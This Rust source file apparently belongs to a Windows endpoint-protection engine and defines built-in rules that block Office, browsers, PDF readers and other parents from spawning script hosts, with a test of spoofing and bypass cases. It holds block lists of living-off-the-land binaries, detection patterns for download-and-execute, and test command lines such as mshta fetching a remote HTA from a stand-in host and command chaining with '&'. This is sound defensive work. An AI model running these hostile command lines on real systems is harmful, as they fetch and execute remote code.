//! Script-host child-process rules, lineage conditions, and built-in templates (#100).

#![forbid(unsafe_code)]

use palisade_core::Uuid7;
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};

use crate::model::{
    Action, Criterion, DenyOptions, Effects, EnforcementOverride, Field, Match, Metadata, OnExpire,
    Operator, Os, Rule, RuleId, RuleMetadata, RuleSet, RuleSetId, RuleSetKind,
};

/// Current version of the built-in child-process rule template pack.
pub const BUILTIN_CHILD_PROCESS_VERSION: &str = "1.0.0";

/// Which ancestor relation a [`ProcessLineageCondition`] tests (#100).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum LineageScope {
    /// Immediate declared parent process (`parent.*`).
    DirectParent,
    /// Grandparent process (`grandparent.*`).
    Grandparent,
    /// Any ancestor process up to `max_depth` (<= 16, `any_ancestor.*`).
    AnyAncestor,
    /// Spoof-aware creating process (`creator.*`; default per #100).
    #[default]
    Creator,
    /// Out-of-tree logical parent correlated across COM/WMI/TaskScheduler (`logical_parent.*`).
    LogicalParent,
}

/// Declarative process-lineage condition (#100).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ProcessLineageCondition {
    /// Image file names of the parent/ancestor process set (e.g. `winword.exe`).
    #[schemars(length(min = 1, max = 25))]
    pub parent_images: Vec<String>,
    /// Lineage scope (`creator`, `direct_parent`, `grandparent`, `any_ancestor`, `logical_parent`).
    #[serde(default)]
    pub scope: LineageScope,
    /// Maximum walk depth when `scope == any_ancestor` (1..=16, default 16).
    #[serde(default = "default_max_depth")]
    #[schemars(range(min = 1, max = 16))]
    pub max_depth: u8,
    /// Negate the lineage match (e.g. "when parent is NOT ...").
    #[serde(default, skip_serializing_if = "core::ops::Not::not")]
    pub negate: bool,
}

const fn default_max_depth() -> u8 {
    16
}

impl ProcessLineageCondition {
    /// Compiles this lineage condition into a policy [`Match`] node.
    #[must_use]
    pub fn to_match(&self) -> Match {
        let field = match self.scope {
            LineageScope::DirectParent => Field::ParentFileName,
            LineageScope::Grandparent => Field::GrandparentFileName,
            LineageScope::AnyAncestor => Field::AnyAncestorFileName,
            LineageScope::Creator => Field::CreatorFileName,
            LineageScope::LogicalParent => Field::LogicalParentFileName,
        };
        let op = if self.negate {
            Operator::NotEquals
        } else {
            Operator::Equals
        };
        Match::Criterion(Criterion::new(
            field,
            op,
            self.parent_images.iter().cloned(),
        ))
    }
}

/// Action taken by a [`ChildProcessRule`] (#100).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum ChildProcessAction {
    /// Deny child process launch.
    #[default]
    Deny,
    /// Audit child process launch (`would_block` / observation).
    Audit,
    /// Allow child process launch.
    Allow,
}

/// Declarative parent -> child process rule (#100).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ChildProcessRule {
    /// Stable rule slug (e.g. `office_to_script_hosts`).
    pub id: String,
    /// Deterministic rule ID.
    pub rule_id: RuleId,
    /// Display name.
    pub name: String,
    /// Parent process set (image names).
    pub parent_set: Vec<String>,
    /// Child process set (image names). Empty with `negate_child_set` means "any child except listed".
    pub child_set: Vec<String>,
    /// When `true`, matches any child NOT in `child_set` (e.g. PDF readers -> any child except updater).
    #[serde(default, skip_serializing_if = "core::ops::Not::not")]
    pub negate_child_set: bool,
    /// Lineage scope (`creator` by default to defeat `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` spoofing).
    #[serde(default)]
    pub scope: LineageScope,
    /// Whether the rule walks all descendants (`any_ancestor`) rather than direct creator/parent.
    #[serde(default, skip_serializing_if = "core::ops::Not::not")]
    pub applies_to_descendants: bool,
    /// Action (`deny`, `audit`, `allow`).
    pub action: ChildProcessAction,
    /// Optional extra command-line / path / exception match combined into the rule via logical AND.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cmdline_condition: Option<Match>,
    /// User-facing block message.
    pub message: String,
    /// Essential Eight / ISM references (e.g. `ISM-1667`, `ISM-1670`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub ism_refs: Vec<String>,
}

/// Protected-descendant ("trusted application protection") flexibility mode (#100).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum DescendantFlexibility {
    /// Enforce trust requirements on direct children only.
    DirectChildren,
    /// Enforce trust requirements on every descendant process in the tree (default).
    #[default]
    AllDescendants,
}

/// Protected-descendant mode configuration for content handlers (#100).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(default, deny_unknown_fields)]
pub struct ProtectedDescendantConfig {
    /// Whether protected-descendant enforcement is enabled.
    pub enabled: bool,
    /// Direct children vs all descendants.
    pub flexibility: DescendantFlexibility,
    /// Protected content-handler image names (office suite, browsers, PDF readers).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub protected_apps: Vec<String>,
    /// Deny untrusted DLL loads into protected applications when the image-load hook is active.
    pub block_untrusted_dll_loads: bool,
}

const fn stable_uuid(band: u16, n: u32) -> Uuid7 {
    let [b_hi, b_lo] = (band & 0x0fff).to_be_bytes();
    let [n0, n1, n2, n3] = n.to_be_bytes();
    let bytes = [
        0x01,
        0x94,
        0x7c,
        0x30,
        0x00,
        0x00,
        0x70 | b_hi,
        b_lo,
        0x80,
        0x00,
        0x00,
        0x00,
        n0,
        n1,
        n2,
        n3,
    ];
    match Uuid7::from_bytes(bytes) {
        Some(u) => u,
        None => unreachable!(),
    }
}

/// Deterministic [`RuleSetId`] for the built-in child-process rule template pack.
#[must_use]
pub fn builtin_child_process_rule_set_id() -> RuleSetId {
    RuleSetId::from(stable_uuid(0x901, 1))
}

fn s(v: &[&str]) -> Vec<String> {
    v.iter().map(|x| (*x).to_owned()).collect()
}

fn crit(field: Field, op: Operator, vals: &[&str]) -> Match {
    Match::Criterion(Criterion::new(field, op, vals.iter().copied()))
}

fn argv_crit(index: i16, op: Operator, vals: &[&str]) -> Match {
    let mut c = Criterion::new(Field::ProcessArgv, op, vals.iter().copied());
    c.arg_index = Some(index);
    Match::Criterion(c)
}

/// Exempts only genuine Chromium-style native messaging `cmd.exe /c` or
/// `cmd.exe /d /c` host launches whose extension origin (`chrome-extension://…`)
/// and native-messaging pipe (`\\.\pipe\chrome.nativeMessaging…`) appear at
/// valid positional `argv` indices, with no shell chaining or nested script host.
fn browser_native_messaging_exemption() -> Match {
    const DISALLOWED_HOST_EXACT: &[&str] = &["cmd"];
    const DISALLOWED_HOST_SUBSTRS: &[&str] = &[
        "powershell",
        "pwsh",
        "powers~",
        "pwsh~",
        "cmd.exe",
        "wscript",
        "cscript",
        "mshta",
        "certutil",
        "rundll32",
        "regsvr32",
    ];
    const EXT_ORIGIN_RE: &[&str] = &[r"chrome-extension://[a-z0-9._-]+/?"];
    const PIPE_PREFIX: &[&str] = &[r"\\.\pipe\chrome.nativeMessaging"];

    let pipe_tail = |direct_idx: i16| {
        Match::Any(vec![
            argv_crit(direct_idx, Operator::StartsWith, PIPE_PREFIX),
            argv_crit(-1, Operator::StartsWith, PIPE_PREFIX),
        ])
    };

    let c_form = Match::All(vec![
        argv_crit(1, Operator::Equals, &["/c"]),
        argv_crit(2, Operator::NotEquals, DISALLOWED_HOST_EXACT),
        argv_crit(2, Operator::NotContains, DISALLOWED_HOST_SUBSTRS),
        argv_crit(3, Operator::Regex, EXT_ORIGIN_RE),
        pipe_tail(4),
    ]);

    let dc_form = Match::All(vec![
        argv_crit(1, Operator::Equals, &["/d"]),
        argv_crit(2, Operator::Equals, &["/c"]),
        argv_crit(3, Operator::NotEquals, DISALLOWED_HOST_EXACT),
        argv_crit(3, Operator::NotContains, DISALLOWED_HOST_SUBSTRS),
        argv_crit(4, Operator::Regex, EXT_ORIGIN_RE),
        pipe_tail(5),
    ]);

    Match::Not(Box::new(Match::All(vec![
        crit(Field::PathFileName, Operator::Equals, &["cmd.exe"]),
        crit(
            Field::ProcessCommandLine,
            Operator::NotContains,
            &["&", "|"],
        ),
        Match::Any(vec![c_form, dc_form]),
    ])))
}

impl ChildProcessRule {
    /// Compiles this [`ChildProcessRule`] into a validated policy [`Rule`].
    #[must_use]
    pub fn to_rule(&self) -> Rule {
        let lineage_scope = if self.applies_to_descendants {
            LineageScope::AnyAncestor
        } else {
            self.scope
        };
        let parent_cond = ProcessLineageCondition {
            parent_images: self.parent_set.clone(),
            scope: lineage_scope,
            max_depth: 16,
            negate: false,
        }
        .to_match();

        let mut clauses = Vec::new();
        if self.negate_child_set {
            // Positive identity anchor: any file name (`*`) AND not in the allowed updater set.
            clauses.push(crit(Field::PathFileName, Operator::Wildcard, &["*"]));
            if !self.child_set.is_empty() {
                clauses.push(Match::Criterion(Criterion::new(
                    Field::PathFileName,
                    Operator::NotEquals,
                    self.child_set.iter().cloned(),
                )));
            }
        } else {
            clauses.push(Match::Criterion(Criterion::new(
                Field::PathFileName,
                Operator::Equals,
                self.child_set.iter().cloned(),
            )));
        }
        clauses.push(parent_cond);
        if let Some(ref extra) = self.cmdline_condition {
            clauses.push(extra.clone());
        }

        let (action, enforcement_override) = match self.action {
            ChildProcessAction::Deny => (
                Action::Deny(DenyOptions::default()),
                EnforcementOverride::Inherit,
            ),
            ChildProcessAction::Audit => (
                Action::Deny(DenyOptions::default()),
                EnforcementOverride::NeverEnforce,
            ),
            ChildProcessAction::Allow => (Action::Allow {}, EnforcementOverride::Inherit),
        };

        let mut tags = self.ism_refs.clone();
        tags.push(format!("child_process_rule/{}", self.id));

        Rule {
            id: self.rule_id,
            display_id: None,
            name: self.name.clone(),
            description: Some(self.message.clone()),
            enabled: true,
            activates_at: None,
            expires_at: None,
            on_expire: OnExpire::default(),
            object_types: Vec::new(),
            match_: Match::All(clauses),
            catch_all: false,
            attribute: false,
            action,
            effects: Effects::default(),
            order: None,
            priority: None,
            enforcement_override,
            scope: None,
            metadata: RuleMetadata::from(Metadata {
                tags,
                ..Metadata::default()
            }),
        }
    }
}

/// Returns all 8 built-in child-process rule templates (#100).
#[must_use]
#[allow(clippy::too_many_lines)]
pub fn builtin_child_process_templates() -> Vec<ChildProcessRule> {
    let mut seq = 1u32;
    let mut next_id = || {
        let id = RuleId::from(stable_uuid(0x910, seq));
        seq += 1;
        id
    };

    let script_hosts_and_lolbins = s(&[
        "powershell.exe",
        "pwsh.exe",
        "cmd.exe",
        "wscript.exe",
        "cscript.exe",
        "mshta.exe",
        "rundll32.exe",
        "regsvr32.exe",
        "certutil.exe",
        "msiexec.exe",
        "wmic.exe",
        "schtasks.exe",
        "forfiles.exe",
        "hh.exe",
        "curl.exe",
        "conhost.exe",
    ]);

    vec![
        // 1. Office suite -> script hosts & LOLBins (ISM-1667)
        ChildProcessRule {
            id: "office_to_script_hosts".to_owned(),
            rule_id: next_id(),
            name: "Block office suite spawning script hosts or LOLBins".to_owned(),
            parent_set: s(&[
                "winword.exe",
                "excel.exe",
                "powerpnt.exe",
                "outlook.exe",
                "msaccess.exe",
                "mspub.exe",
                "onenote.exe",
                "visio.exe",
            ]),
            child_set: script_hosts_and_lolbins.clone(),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Deny,
            cmdline_condition: None,
            message: "Office suite applications are not permitted to launch script hosts or system utilities (ISM-1667).".to_owned(),
            ism_refs: s(&["ISM-1667"]),
        },
        // 2. PDF readers -> any child except own updater (ISM-1670)
        ChildProcessRule {
            id: "pdf_to_child_processes".to_owned(),
            rule_id: next_id(),
            name: "Block PDF readers spawning child processes except updater".to_owned(),
            parent_set: s(&[
                "acrord32.exe",
                "acrobat.exe",
                "foxitpdfreader.exe",
                "sumatrapdf.exe",
            ]),
            child_set: s(&["armsvc.exe", "updater.exe", "acrobatupdater.exe"]),
            negate_child_set: true,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Deny,
            cmdline_condition: None,
            message: "PDF readers are not permitted to spawn child processes (ISM-1670).".to_owned(),
            ism_refs: s(&["ISM-1670"]),
        },
        // 3. Browsers -> script hosts (with native-messaging exception)
        ChildProcessRule {
            id: "browser_to_script_hosts".to_owned(),
            rule_id: next_id(),
            name: "Block browsers spawning script hosts (except native messaging)".to_owned(),
            parent_set: s(&["chrome.exe", "msedge.exe", "firefox.exe", "brave.exe"]),
            child_set: s(&[
                "powershell.exe",
                "pwsh.exe",
                "cmd.exe",
                "wscript.exe",
                "cscript.exe",
                "mshta.exe",
            ]),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Deny,
            cmdline_condition: Some(browser_native_messaging_exemption()),
            message: "Web browsers are not permitted to spawn script hosts.".to_owned(),
            ism_refs: s(&["ISM-1491"]),
        },
        // 4. Script hosts -> script hosts
        ChildProcessRule {
            id: "script_host_to_shell".to_owned(),
            rule_id: next_id(),
            name: "Block WSH/mshta spawning PowerShell or cmd".to_owned(),
            parent_set: s(&["wscript.exe", "cscript.exe", "mshta.exe"]),
            child_set: s(&["powershell.exe", "pwsh.exe", "cmd.exe"]),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Deny,
            cmdline_condition: None,
            message: "Script hosts (wscript, cscript, mshta) are not permitted to spawn shells.".to_owned(),
            ism_refs: s(&["ISM-1491"]),
        },
        // 5. Explorer Run-dialog -> script hosts with network/obfuscation (ClickFix)
        ChildProcessRule {
            id: "explorer_clickfix".to_owned(),
            rule_id: next_id(),
            name: "ClickFix: Explorer spawning script hosts with network or obfuscation".to_owned(),
            parent_set: s(&["explorer.exe"]),
            child_set: s(&[
                "powershell.exe",
                "pwsh.exe",
                "cmd.exe",
                "mshta.exe",
                "conhost.exe",
            ]),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Audit,
            cmdline_condition: Some(Match::Any(vec![
                crit(Field::ProcessParam, Operator::Equals, &["EncodedCommand"]),
                crit(
                    Field::ProcessArgv,
                    Operator::Contains,
                    &["http://", "https://", "--headless", "DownloadString", "iex"],
                ),
                crit(
                    Field::ProcessCommandLine,
                    Operator::Contains,
                    &["http://", "https://", "--headless", "DownloadString", "iex"],
                ),
            ])),
            message: "Suspicious Run-dialog script invocation blocked (ClickFix pattern).".to_owned(),
            ism_refs: s(&["ISM-1544"]),
        },
        // 6. LNK-launched msiexec/mshta targeting user-writable paths
        ChildProcessRule {
            id: "lnk_msiexec_mshta_user_writable".to_owned(),
            rule_id: next_id(),
            name: "Block Explorer-launched msiexec/mshta from user-writable paths".to_owned(),
            parent_set: s(&["explorer.exe"]),
            child_set: s(&["msiexec.exe", "mshta.exe"]),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Deny,
            cmdline_condition: Some(Match::Any(vec![
                crit(
                    Field::ProcessArgv,
                    Operator::Contains,
                    &[r"\Users\", r"\AppData\", r"\Temp\", r"\Downloads\"],
                ),
                crit(
                    Field::ProcessCommandLine,
                    Operator::Contains,
                    &[r"\Users\", r"\AppData\", r"\Temp\", r"\Downloads\"],
                ),
            ])),
            message: "Shortcut-launched installer or HTA from a user-writable path is blocked.".to_owned(),
            ism_refs: s(&["ISM-1657", "ISM-1870"]),
        },
        // 7. winlogon -> cmd (accessibility backdoor pattern)
        ChildProcessRule {
            id: "winlogon_to_shell".to_owned(),
            rule_id: next_id(),
            name: "Block winlogon spawning command shells (accessibility backdoor)".to_owned(),
            parent_set: s(&["winlogon.exe", "sethc.exe", "utilman.exe", "osk.exe"]),
            child_set: s(&["cmd.exe", "powershell.exe", "pwsh.exe"]),
            negate_child_set: false,
            scope: LineageScope::AnyAncestor,
            applies_to_descendants: true,
            action: ChildProcessAction::Deny,
            cmdline_condition: None,
            message: "Accessibility and logon binaries must not launch interactive shells.".to_owned(),
            ism_refs: s(&["ISM-0846"]),
        },
        // 8. wmiprvse -> script hosts (WMI lateral execution)
        ChildProcessRule {
            id: "wmiprvse_to_script_hosts".to_owned(),
            rule_id: next_id(),
            name: "Block WMI provider host spawning script hosts".to_owned(),
            parent_set: s(&["wmiprvse.exe"]),
            child_set: s(&[
                "powershell.exe",
                "pwsh.exe",
                "cmd.exe",
                "wscript.exe",
                "cscript.exe",
                "mshta.exe",
            ]),
            negate_child_set: false,
            scope: LineageScope::Creator,
            applies_to_descendants: false,
            action: ChildProcessAction::Audit,
            cmdline_condition: None,
            message: "WMI lateral execution of script hosts is restricted.".to_owned(),
            ism_refs: s(&["ISM-1491"]),
        },
    ]
}

/// Compiles [`builtin_child_process_templates`] into a [`RuleSet`] (#100).
#[must_use]
pub fn builtin_child_process_rule_set() -> RuleSet {
    RuleSet {
        id: builtin_child_process_rule_set_id(),
        name: "palisade.builtin.child_process".to_owned(),
        description: Some("Built-in script-host child-process rules (#100).".to_owned()),
        version: Some(BUILTIN_CHILD_PROCESS_VERSION.to_owned()),
        kind: RuleSetKind::Blocklist,
        mandatory: false,
        os: Os::Windows,
        read_only: true,
        hidden: false,
        mode_override: None,
        allow_child_suppress: Some(false),
        category_path: Some("Scripts/ChildProcess".to_owned()),
        band: 0,
        rules: builtin_child_process_templates()
            .into_iter()
            .map(|r| r.to_rule())
            .collect(),
        metadata: Metadata::default(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::context::{EvaluationContext, ProcessAncestor, ProcessContext};
    use crate::evaluate::{Evaluator, Subject};
    use crate::facts::{ObjectFacts, PathFact, PathVariables};
    use crate::model::{
        Mode, ObjectType, Policy, PolicyDocument, PolicyId, PolicySettings, PrecedenceModel,
    };
    use crate::schema;
    use palisade_core::path::VolumeMap;

    #[test]
    fn spoofed_parent_from_winword_is_still_denied_via_creator_lineage() {
        let rs = builtin_child_process_rule_set();
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(stable_uuid(0x920, 1)),
                name: "Child Process Test".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs.id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![rs],
        }
        .validate()
        .expect("child process rule set must validate");

        let eval = Evaluator::new(&doc).expect("compiles");
        let vars = PathVariables::new();
        let ps_facts = ObjectFacts::new().with_path(PathFact::new(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            &VolumeMap::default(),
        ));

        // Declared parent spoofed to explorer.exe, real creator is WINWORD.EXE.
        let mut ctx = EvaluationContext::new();
        ctx.process = ProcessContext {
            parent: ProcessAncestor {
                file_name: Some("explorer.exe".to_owned()),
                ..ProcessAncestor::default()
            },
            creator: ProcessAncestor {
                file_name: Some("WINWORD.EXE".to_owned()),
                ..ProcessAncestor::default()
            },
            ..ProcessContext::with_command_line("powershell.exe -c whoami")
        };
        let d = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &ps_facts,
                variables: &vars,
                context: &ctx,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d.outcome().stops(), "spoofed parent must still be denied");

        // Browser native-messaging exception: chrome -> cmd with nativeMessaging pipe is NOT blocked by browser_to_script_hosts.
        let cmd_facts = ObjectFacts::new().with_path(PathFact::new(
            r"C:\Windows\System32\cmd.exe",
            &VolumeMap::default(),
        ));
        let mut nm_ctx = EvaluationContext::new();
        nm_ctx.process = ProcessContext {
            creator: ProcessAncestor {
                file_name: Some("chrome.exe".to_owned()),
                ..ProcessAncestor::default()
            },
            ..ProcessContext::with_command_line(
                r#"cmd.exe /c host.exe chrome-extension://abcdef/ \\.\pipe\chrome.nativeMessaging.in.1"#,
            )
        };
        let d_nm = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &cmd_facts,
                variables: &vars,
                context: &nm_ctx,
            },
            crate::decision::TraceId([0; 16]),
        );
        // Not matched by browser_to_script_hosts (falls through to unknown/default).
        assert!(d_nm.matched_rule().is_none());

        // Chromium `/d /c` native-messaging form with `--parent-window` and pipes is also exempted.
        let mut nm_dc_ctx = EvaluationContext::new();
        nm_dc_ctx.process = ProcessContext {
            creator: ProcessAncestor {
                file_name: Some("msedge.exe".to_owned()),
                ..ProcessAncestor::default()
            },
            ..ProcessContext::with_command_line(
                r#"cmd.exe /d /c "C:\Program Files\Ext\host.cmd" chrome-extension://abcdefghijklmnop/ --parent-window=42 < \\.\pipe\chrome.nativeMessaging.in.1 > \\.\pipe\chrome.nativeMessaging.out.1"#,
            )
        };
        let d_nm_dc = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &cmd_facts,
                variables: &vars,
                context: &nm_dc_ctx,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d_nm_dc.matched_rule().is_none());

        // Attacker-injected `chrome-extension://` substrings MUST NOT bypass `browser_to_script_hosts`.
        let bypass_attempts: &[(&str, &str)] = &[
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                r#"powershell.exe -c "echo chrome-extension://abcdef/ \\.\pipe\chrome.nativeMessaging.in.1""#,
            ),
            (
                r"C:\Windows\System32\mshta.exe",
                r#"mshta.exe http://evil.invalid/a.hta?q=chrome-extension://abcdef/"#,
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                r#"cmd.exe /c calc.exe --note chrome-extension://abcdef/ \\.\pipe\chrome.nativeMessaging.in.1"#,
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                r#"cmd.exe /c host.exe chrome-extension://abcdef/ \\.\pipe\chrome.nativeMessaging.in.1 & calc.exe"#,
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                r#"cmd.exe /c powershell.exe chrome-extension://abcdef/ \\.\pipe\chrome.nativeMessaging.in.1"#,
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                r#"cmd.exe /c host.exe chrome-extension://abcdef/"#,
            ),
        ];
        for &(child_path, cmdline) in bypass_attempts {
            let child_facts =
                ObjectFacts::new().with_path(PathFact::new(child_path, &VolumeMap::default()));
            let mut bctx = EvaluationContext::new();
            bctx.process = ProcessContext {
                creator: ProcessAncestor {
                    file_name: Some("chrome.exe".to_owned()),
                    ..ProcessAncestor::default()
                },
                ..ProcessContext::with_command_line(cmdline)
            };
            let d_bypass = eval.evaluate(
                &Subject {
                    object_type: ObjectType::Executable,
                    facts: &child_facts,
                    variables: &vars,
                    context: &bctx,
                },
                crate::decision::TraceId([0; 16]),
            );
            assert!(
                d_bypass.outcome().stops(),
                "bypass attempt must be blocked: `{cmdline}` -> {d_bypass:?}"
            );
        }

        // Quote-split user-writable path in `lnk_msiexec_mshta_user_writable` is still denied.
        let msi_facts = ObjectFacts::new().with_path(PathFact::new(
            r"C:\Windows\System32\msiexec.exe",
            &VolumeMap::default(),
        ));
        let mut lnk_ctx = EvaluationContext::new();
        lnk_ctx.process = ProcessContext {
            creator: ProcessAncestor {
                file_name: Some("explorer.exe".to_owned()),
                ..ProcessAncestor::default()
            },
            ..ProcessContext::with_command_line(r#"msiexec.exe /i "C:\Us""ers\alice\evil.msi""#)
        };
        let d_lnk = eval.evaluate(
            &Subject {
                object_type: ObjectType::Executable,
                facts: &msi_facts,
                variables: &vars,
                context: &lnk_ctx,
            },
            crate::decision::TraceId([0; 16]),
        );
        assert!(d_lnk.outcome().stops());
    }
}
